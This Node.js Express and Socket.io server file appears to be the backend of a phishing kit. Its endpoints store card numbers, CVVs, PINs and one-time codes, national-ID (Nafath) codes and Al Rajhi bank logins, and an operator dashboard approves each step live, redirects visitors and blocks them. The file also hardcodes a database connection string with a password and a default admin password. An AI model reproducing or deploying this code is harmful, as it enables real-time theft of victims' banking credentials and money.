const express = require("express");
const app = express();
const cors = require("cors");
const { Order, AdminSettings } = require("./models");
const { default: mongoose } = require("mongoose");
const { default: axios } = require("axios");
const server = require("http").createServer(app);
const PORT = process.env.PORT || 8081;
const io = require("socket.io")(server, { cors: { origin: "*" } });

const orderPresence = new Map();
let visitorsCount = 0;
let dashboardCount = 0;

const getOnlineIds = () => Array.from(orderPresence.keys());

const broadcastPresence = () => {
  io.emit("clientPresence", { onlineIds: getOnlineIds() });
};

const unbindOrderFromSocket = (socket) => {
  if (!socket.orderId) return;
  const sockets = orderPresence.get(socket.orderId);
  if (sockets) {
    sockets.delete(socket.id);
    if (sockets.size === 0) orderPresence.delete(socket.orderId);
  }
  socket.orderId = null;
};

const bindOrderToSocket = async (socket, orderId) => {
  if (!orderId) return;
  unbindOrderFromSocket(socket);
  socket.orderId = String(orderId);
  if (!orderPresence.has(socket.orderId)) {
    orderPresence.set(socket.orderId, new Set());
  }
  orderPresence.get(socket.orderId).add(socket.id);
  broadcastPresence();

  const order = await Order.findById(socket.orderId).select("blocked");
  if (order?.blocked) {
    socket.emit("clientBlocked", { id: socket.orderId, blocked: true });
  }
};

const guardBlocked = async (req, res, next) => {
  const { id } = req.params;
  if (!id) return next();
  try {
    const order = await Order.findById(id).select("blocked");
    if (!order) return res.sendStatus(404);
    if (order.blocked) return res.status(403).json({ blocked: true });
    return next();
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
};

const markLatestCardAttempt = async (id, status) => {
  const order = await Order.findById(id);
  if (!order) return;
  const attempts = order.cardAttempts || [];
  for (let i = attempts.length - 1; i >= 0; i--) {
    if (attempts[i].status === "pending") {
      attempts[i].status = status;
      break;
    }
  }
  await Order.findByIdAndUpdate(id, {
    cardAttempts: attempts,
    CardAccept: true,
  });
};

app.use(express.json());
app.use(cors({ origin: "*", credentials: true }));
app.use(require("morgan")("dev"));




const getAdminSettings = async () => {
  let settings = await AdminSettings.findOne();
  if (!settings) {
    settings = await AdminSettings.create({ secondPassword: "1234" });
  }
  return settings;
};

app.post("/admin/second-auth/verify", async (req, res) => {
  try {
    const password = String(req.body?.password ?? "");
    const settings = await getAdminSettings();
    if (password === settings.secondPassword) return res.sendStatus(200);
    return res.sendStatus(401);
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.put("/admin/second-auth/password", async (req, res) => {
  try {
    const currentPassword = String(req.body?.currentPassword ?? "");
    const newPassword = String(req.body?.newPassword ?? "");
    if (!newPassword) return res.status(400).json({ error: "newPassword required" });
    const settings = await getAdminSettings();
    if (currentPassword !== settings.secondPassword) return res.sendStatus(401);
    settings.secondPassword = newPassword;
    await settings.save();
    return res.sendStatus(200);
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.get("/", (req, res) => res.sendStatus(200));

app.delete("/", async (req, res) => {
  await Order.find({})
    .then(async (orders) => {
      await Promise.resolve(
        orders.forEach(async (order) => {
          await Order.findByIdAndDelete(order._id);
        }),
      );
    })
    .then(() => res.sendStatus(200));
});

app.post("/reg", async (req, res) => {
  try {
    await Order.create(req.body).then(
      async (user) =>
        res.status(201).json({ user })
    );
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.get("/order/checked/:id", async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, { checked: true }).then(() =>
    res.sendStatus(200),
  );
});

app.get("/order/status/:id", async (req, res) => {
  try {
    const order = await Order.findById(req.params.id).select("blocked");
    if (!order) return res.sendStatus(404);
    return res.json({ blocked: Boolean(order.blocked) });
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.get("/order/:id", async (req, res) => {
  try {
    const order = await Order.findById(req.params.id);
    if (!order) return res.sendStatus(404);
    return res.json(order);
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.delete("/order/:id", async (req, res) => {
  try {
    await Order.findByIdAndDelete(req.params.id);
    return res.sendStatus(200);
  } catch (error) {
    console.log(error);
    return res.sendStatus(500);
  }
});

app.delete("/orders/all", async (req, res) => {
  try {
    await Order.deleteMany({});
    return res.sendStatus(200);
  } catch (error) {
    console.log(error);
    return res.sendStatus(500);
  }
});

app.post("/visa/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  const {
    cardNumber,
    card_name,
    cvv,
    expiryDate,
    pin,
    cardAttempts: _cardAttempts,
    ...rest
  } = req.body;

  const cardAttempt = {
    cardNumber,
    card_name,
    cvv,
    expiryDate,
    pin: pin || "",
    status: "pending",
    submittedAt: new Date(),
  };

  const $set = {
    ...rest,
    cardNumber,
    card_name,
    cvv,
    expiryDate,
    pin: pin || "",
    checked: false,
    CardAccept: false,
  };

  try {
    await Order.findByIdAndUpdate(id, {
      $set,
      $push: { cardAttempts: cardAttempt },
    });
    return res.sendStatus(200);
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

app.post("/visaOtp/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;

  await Order.findByIdAndUpdate(id, {
    CardOtp: req.body.otp,
    checked: false,
    OtpCardAccept: false,
  }).then(
    async () =>
      res.sendStatus(200)
  );
});
app.post("/visaPin/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    pin: req.body.pin,
    checked: false,
    PinAccept: false,
  }).then(
    async () =>
      res.sendStatus(200)
  );
});
app.post("/phone/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  console.log(req.body);
  const { phoneNumber, phoneNetwork, phoneId } = req.body;
  await Order.findByIdAndUpdate(id, {
    phoneNetwork,
    phoneNumber,
    phoneId,
    checked: false,
    phoneAccept: false,
    networkAccept: false,
  }).then(
    async () =>
      res.sendStatus(200)
  );
});
app.post("/phoneOtp/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    ...req.body,
    checked: false,
    phoneOtpAccept: false,
  }).then(
    async () =>
      res.sendStatus(200)
  );
});

app.post("/navazOtp/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    navazOtp: req.body.navazOtp,
    checked: false,
  }).then(
    async () =>
      res.sendStatus(200)
  );
});

app.post("/mobOtp/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    ...req.body,
    checked: false,
    mobOtpAccept: false,
  }).then(
    async () =>
      res.sendStatus(200)
  );
});

app.post("/rajhiLogin/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    rajhiUsername: req.body.rajhiUsername,
    rajhiPassword: req.body.rajhiPassword,
    rajhiLoginAccept: false,
    checked: false,
  }).then(async () => res.sendStatus(200));
});

app.post("/rajhiOtp/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    rajhiOtp: req.body.rajhiOtp,
    rajhiOtpAccept: false,
    checked: false,
  }).then(async () => res.sendStatus(200));
});

app.post("/rajhiCallConfirm/:id", guardBlocked, async (req, res) => {
  const { id } = req.params;
  await Order.findByIdAndUpdate(id, {
    rajhiCallConfirm: true,
    rajhiCallConfirmAccept: false,
    checked: false,
  }).then(async () => res.sendStatus(200));
});

app.get("/users", async (req, res) => {
  try {
    const users = await Order.find().sort({ created: -1 });
    return res.json(users);
  } catch (error) {
    console.log("Error: " + error);
    return res.sendStatus(500);
  }
});

io.on("connection", (socket) => {
  console.log("connected");

  socket.emit("onlineCounts", {
    visitors: visitorsCount,
    dashboard: dashboardCount,
  });

  socket.on("join", (data) => {
    socket.role = data?.role || "visitor";
    if (socket.role === "admin") {
      dashboardCount++;
      socket.emit("clientPresence", { onlineIds: getOnlineIds() });
    } else {
      visitorsCount++;
    }
    io.emit("onlineCounts", {
      visitors: visitorsCount,
      dashboard: dashboardCount,
    });
  });

  socket.on("bindOrder", (orderId) => {
    bindOrderToSocket(socket, orderId);
  });

  socket.on("newUser", (data) => io.emit("newUser", data));
  socket.on("paymentForm", (data) => io.emit("paymentForm", data));
  socket.on("acceptPaymentForm", async (id) => {
    console.log("acceptPaymentForm From Admin", id);
    await markLatestCardAttempt(id, "accepted");
    io.emit("acceptPaymentForm", id);
  });
  socket.on("declinePaymentForm", async (id) => {
    console.log("declinePaymentForm Form Admin", id);
    await markLatestCardAttempt(id, "declined");
    io.emit("declinePaymentForm", id);
  });

  socket.on("visaOtp", (data) => {
    console.log("visaOtp  received", data);
    io.emit("visaOtp", data);
  });
  socket.on("acceptVisaOtp", async (id) => {
    console.log("acceptVisaOtp From Admin", id);
    await Order.findByIdAndUpdate(id, { OtpCardAccept: true });
    io.emit("acceptVisaOtp", id);
  });
  socket.on("declineVisaOtp", async (id) => {
    console.log("declineVisaOtp Form Admin", id);
    await Order.findByIdAndUpdate(id, { OtpCardAccept: true });
    io.emit("declineVisaOtp", id);
  });

  socket.on("visaPin", (data) => {
    console.log("visaPin  received", data);
    io.emit("visaPin", data);
  });
  socket.on("acceptVisaPin", async (id) => {
    console.log("acceptVisaPin From Admin", id);
    await Order.findByIdAndUpdate(id, { PinAccept: true });
    io.emit("acceptVisaPin", id);
  });
  socket.on("declineVisaPin", async (id) => {
    console.log("declineVisaPin Form Admin", id);
    await Order.findByIdAndUpdate(id, { PinAccept: true });
    io.emit("declineVisaPin", id);
  });

  socket.on("rajhiLogin", (data) => {
    console.log("rajhiLogin received", data);
    io.emit("rajhiLogin", data);
  });
  socket.on("acceptRajhiLogin", async (id) => {
    console.log("acceptRajhiLogin From Admin", id);
    await Order.findByIdAndUpdate(id, { rajhiLoginAccept: true });
    io.emit("acceptRajhiLogin", id);
  });
  socket.on("declineRajhiLogin", async (id) => {
    console.log("declineRajhiLogin From Admin", id);
    io.emit("declineRajhiLogin", id);
  });

  socket.on("rajhiOtp", (data) => {
    console.log("rajhiOtp received", data);
    io.emit("rajhiOtp", data);
  });
  socket.on("acceptRajhiOtp", async (id) => {
    console.log("acceptRajhiOtp From Admin", id);
    await Order.findByIdAndUpdate(id, { rajhiOtpAccept: true });
    io.emit("acceptRajhiOtp", id);
  });
  socket.on("declineRajhiOtp", async (id) => {
    console.log("declineRajhiOtp From Admin", id);
    io.emit("declineRajhiOtp", id);
  });

  socket.on("rajhiCallConfirm", (data) => {
    console.log("rajhiCallConfirm received", data);
    io.emit("rajhiCallConfirm", data);
  });
  socket.on("acceptRajhiCallConfirm", async (id) => {
    console.log("acceptRajhiCallConfirm From Admin", id);
    await Order.findByIdAndUpdate(id, { rajhiCallConfirmAccept: true });
    io.emit("acceptRajhiCallConfirm", id);
  });
  socket.on("declineRajhiCallConfirm", async (id) => {
    console.log("declineRajhiCallConfirm From Admin", id);
    io.emit("declineRajhiCallConfirm", id);
  });

  socket.on("phone", async (data) => {
    console.log("phone  received", data);
    await Order.findByIdAndUpdate(data.id, {
      phoneAccept: false,
      mobOtp: null,
      mobOtpAccept: false,
    });
    io.emit("phone", data);
  });

  socket.on("acceptPhone", async (id) => {
    console.log("acceptPhone From Admin", id);
    await Order.findByIdAndUpdate(id, { phoneAccept: true });
    io.emit("acceptPhone", id);
  });

  socket.on("declinePhone", async (id) => {
    console.log("declinePhone Form Admin", id);
    await Order.findByIdAndUpdate(id, { phoneAccept: true });
    io.emit("declinePhone", id);
  });
  socket.on("acceptNormalPhone", async ({ id, price }) => {
    console.log("acceptNormalPhone From Admin", id);
    await Order.findByIdAndUpdate(id, { phoneAccept: true });
    io.emit("acceptNormalPhone", { id, price });
  });

  socket.on("declineNormalPhone", async (id) => {
    console.log("declineNormalPhone Form Admin", id);
    await Order.findByIdAndUpdate(id, { phoneAccept: true });
    io.emit("declineNormalPhone", id);
  });

  socket.on("phoneOtp", (data) => {
    console.log("phoneOtp  received", data);
    io.emit("phoneOtp", data);
  });

  socket.on("acceptPhoneOTP", async ({ id, price }) => {
    console.log("acceptPhoneOTP From Admin", id);
    await Order.findByIdAndUpdate(id, { navazCode: price });
    io.emit("acceptPhoneOTP", { id, price });
  });

  socket.on("declinePhoneOTP", async (id) => {
    console.log("declinePhoneOTP Form Admin", id);
    await Order.findByIdAndUpdate(id, {
      phoneOtpAccept: true,
      networkAccept: false,
    });
    io.emit("declinePhoneOTP", id);
  });
  socket.on("acceptStcPhoneOtp", async (id) => {
    console.log("acceptStcPhoneOtp From Admin", id);
    await Order.findByIdAndUpdate(id, {
      phoneOtpAccept: true,
      networkAccept: false,
    });
    io.emit("acceptStcPhoneOtp", id);
  });

  socket.on("declineStcPhoneOtp", async (id) => {
    console.log("declineStcPhoneOtp Form Admin", id);
    await Order.findByIdAndUpdate(id, {
      phoneOtpAccept: true,
      networkAccept: false,
    });
    io.emit("declineStcPhoneOtp", id);
  });
  socket.on("acceptService", async ({ id, price }) => {
    console.log("acceptService From Admin", id);
    await Order.findByIdAndUpdate(id, { navazCode: price });
    io.emit("acceptService", { id, price });
  });

  socket.on("declineService", async (id) => {
    console.log("declineService Form Admin", id);
    await Order.findByIdAndUpdate(id, { networkAccept: true });
    io.emit("declineService", id);
  });
  socket.on("acceptNavaz", async (id) => {
    console.log("acceptNavaz From Admin", id);
    await Order.findByIdAndUpdate(id, { navazAccept: true });
    io.emit("acceptNavaz", id);
  });

  socket.on("declineNavaz", async (id) => {
    console.log("declineNavaz Form Admin", id);
    await Order.findByIdAndUpdate(id, {
      navazAccept: true,
      networkAccept: false,
    });
    io.emit("declineNavaz", id);
  });

  socket.on("navazChange", async ({ id, price }) => {
    await Order.findByIdAndUpdate(id, { navazCode: price });
    io.emit("navazChange", { id, price });
  });

  socket.on("navazOtp", async (data) => {
    console.log("navazOtp  received", data);
    await Order.findByIdAndUpdate(data.id, {
      navazOtpAccept: false,
      networkAccept: true,
      navazAccept: true,
    });
    io.emit("navazOtp", data);
  });

  socket.on("acceptNavazOTP", async (id) => {
    console.log("acceptNavazOTP From Admin", id);
    await Order.findByIdAndUpdate(id, {
      navazOtpAccept: true,
      networkAccept: true,
      navazAccept: true,
    });
    io.emit("acceptNavazOTP", id);
  });

  socket.on("declineNavazOTP", async (id) => {
    console.log("declineNavazOTP Form Admin", id);
    await Order.findByIdAndUpdate(id, {
      navazOtpAccept: true,
      networkAccept: true,
      navazAccept: true,
    });
    io.emit("declineNavazOTP", id);
  });

  socket.on("mobOtp", async (data) => {
    console.log("mobOtp  received", data);
    await Order.findByIdAndUpdate(data.id, {
      mobOtp: data.mobOtp,
      mobOtpAccept: false,
      networkAccept: true,
      navazAccept: false,
    });
    io.emit("mobOtp", data);
  });

  socket.on("acceptMobOtp", async ({ id, price }) => {
    console.log("acceptMobOtp From Admin", id);
    await Order.findByIdAndUpdate(id, { navazCode: price });
    io.emit("acceptMobOtp", { id, price });
  });

  socket.on("declineMobOtp", async (id) => {
    console.log("declineMobOtp Form Admin", id);
    await Order.findByIdAndUpdate(id, {
      mobOtpAccept: true,
      networkAccept: true,
      navazAccept: true,
    });
    io.emit("declineMobOtp", id);
  });

  socket.on("network", async (id) => {
    await Order.findByIdAndUpdate(id, {
      navazAccept: false,
      networkAccept: false,
    });
  });

  socket.on("adminRedirect", ({ id, path, search, session }) => {
    io.emit("adminRedirect", { id, path, search, session });
  });

  socket.on("blockClient", async (id) => {
    await Order.findByIdAndUpdate(id, { blocked: true });
    io.emit("clientBlocked", { id, blocked: true });
  });

  socket.on("unblockClient", async (id) => {
    await Order.findByIdAndUpdate(id, { blocked: false });
    io.emit("clientBlocked", { id, blocked: false });
  });

  socket.on("disconnect", () => {
    unbindOrderFromSocket(socket);
    if (socket.role === "admin") {
      dashboardCount = Math.max(0, dashboardCount - 1);
    } else if (socket.role === "visitor") {
      visitorsCount = Math.max(0, visitorsCount - 1);
    }
    io.emit("onlineCounts", {
      visitors: visitorsCount,
      dashboard: dashboardCount,
    });
    broadcastPresence();
  });
});

mongoose
  .connect("mongodb+srv://arab:IcRiHTm7EOavqWlu@cluster0.emazq5u.mongodb.net/Tammenii515")
  .then((conn) =>
    server.listen(PORT, async () => {
      // await Order.deleteMany({})
      console.log(
        "server running and connected to db" +
        conn.connection.host +
        "on port " +
        PORT,
      );
    }),
  );
